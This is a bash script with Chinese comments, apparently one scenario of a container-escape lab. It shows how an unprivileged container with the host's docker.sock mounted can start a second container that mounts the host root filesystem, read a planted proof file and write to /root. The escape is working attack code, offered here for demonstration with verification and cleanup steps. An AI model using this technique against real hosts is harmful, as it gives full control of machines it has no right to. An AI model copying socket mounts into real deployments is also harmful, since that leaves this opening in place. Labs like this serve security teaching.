#!/usr/bin/env bash
# =============================================================================
# 场景2：挂载宿主 docker.sock 逃逸
# 一个"无特权"容器，只要能访问宿主的 /var/run/docker.sock，
# 就能指挥宿主 Docker daemon 新建一个挂了宿主根目录的容器，从而完全控制宿主。
# 用法： sudo ./run.sh
# =============================================================================
set -euo pipefail
cd "$(dirname "$0")"
# shellcheck source=../../scripts/lib.sh
. ../../scripts/lib.sh

require_root
ensure_docker
ensure_image "$ALPINE_IMG"
ensure_image "$DOCKERCLI_IMG"   # 容器内需要 docker 客户端来调 socket
plant_host_proof

rm -f /root/escape_via_sock.txt

step "场景2：容器内挂 docker.sock，借宿主 daemon 逃逸"
echo "触发命令： docker run --rm -v /var/run/docker.sock:/var/run/docker.sock $DOCKERCLI_IMG ..."
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock "$DOCKERCLI_IMG" sh -c "
  echo '[容器内] 我是一个无特权容器（没有 --privileged、没加 cap），'
  echo '[容器内] 但启动时把宿主的 docker.sock 挂了进来。id：'\$(id)
  echo '[容器内] 直接和宿主 daemon 对话，列出宿主上的镜像：'
  docker images --format '    {{.Repository}}:{{.Tag}}'
  echo '[容器内] 让宿主 daemon 新建一个把宿主 / 挂进来的容器，读写宿主：'
  docker run --rm -v /:/host $ALPINE_IMG sh -c '
    echo \"    读到宿主标记文件：\$(cat /host${HOST_PROOF})\";
    echo escaped-via-docker-sock-\$(date +%s) > /host/root/escape_via_sock.txt;
    echo \"    已向宿主 /root 写入 escape_via_sock.txt\"
  '
"
step "宿主侧验证"
if [ -f /root/escape_via_sock.txt ]; then
  ok "宿主上出现了经由 docker.sock 创建的容器写入的文件： $(cat /root/escape_via_sock.txt)"
else
  err "未发现逃逸文件（实验未成功？）"
fi

echo
warn "实验完成。运行 ../../scripts/cleanup.sh 清理证据文件。"
